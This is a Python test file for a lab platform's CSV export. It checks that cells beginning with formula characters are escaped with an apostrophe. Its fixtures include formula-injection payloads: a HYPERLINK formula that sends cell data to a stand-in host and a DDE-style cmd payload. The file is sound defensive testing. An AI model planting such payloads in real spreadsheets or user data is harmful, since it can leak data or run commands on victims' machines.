# SPDX-License-Identifier: AGPL-3.0-only
# Copyright (c) 2026 LabLynx, Inc.
# oap-vocabulary: compatibility-api - this file proves behavior through the Compatibility API's own paths
"""A CSV the platform writes never hands a spreadsheet a formula.

A record's export and the usage report carry text people typed. A cell that begins with =, +, -, @, a tab or a
carriage return is written with a leading apostrophe; a plain number is left alone."""
import csv
import io
import json

import pytest

from oap import csvsafe

HOSTILE = ['=HYPERLINK("https://example.invalid/?"&B2,"x")', "+1+cmd|' /C calc'!B2", "-2+3", "@SUM(B1:B9)",
           "\t=1", "\r=1"]


@pytest.mark.parametrize("v", HOSTILE)
def test_a_cell_that_starts_a_formula_is_written_as_text(v):
    assert csvsafe.cell(v) == "'" + v


@pytest.mark.parametrize("v", ["-4.5", "+3", "-1e-3", "12", "", "plain", "a=b", 7, -2.5, None])
def test_a_number_or_ordinary_text_is_left_alone(v):
    assert csvsafe.cell(v) == v


def _rows(text):
    return list(csv.reader(io.StringIO(text.lstrip("﻿"))))


def test_a_records_export_neutralizes_its_title_tags_and_fields(client, world):
    h = world.h("alice")
    meta = json.dumps({"extra_fields": {"Lot": {"type": "text", "value": "@SUM(B1:B9)"},
                                        "=Name": {"type": "text", "value": "-4.5"}}})
    r = client.post("/api/v2/experiments", json={"title": HOSTILE[0], "metadata": meta, "tags": ["=cmd"]}, headers=h)
    assert r.status_code == 201, r.text
    eid = int(r.headers["location"].rsplit("/", 1)[-1])
    text = client.get("/api/v2/experiments/%d" % eid, params={"format": "csv"}, headers=h).content.decode("utf-8")
    head, row = _rows(text)[:2]
    got = dict(zip(head, row))
    assert got["title"] == "'" + HOSTILE[0], got["title"]
    assert got["Lot"] == "'@SUM(B1:B9)" and got["'=Name"] == "-4.5", got
    assert got["tags"].startswith("'="), got["tags"]


def test_the_usage_report_neutralizes_a_persons_name(client, world):
    me = client.get("/api/v2/users/me", headers=world.h("alice")).json()
    r = client.patch("/api/v2/users/%d" % me["userid"], json={"firstname": "=1+1"}, headers=world.h("sys"))
    assert r.status_code == 200, r.text
    text = client.get("/api/v2/reports", params={"format": "csv"}, headers=world.h("sys")).content.decode("utf-8")
    rows = _rows(text)
    i = rows[0].index("firstname")
    names = [x[i] for x in rows[1:]]
    assert "'=1+1" in names and "=1+1" not in names, names
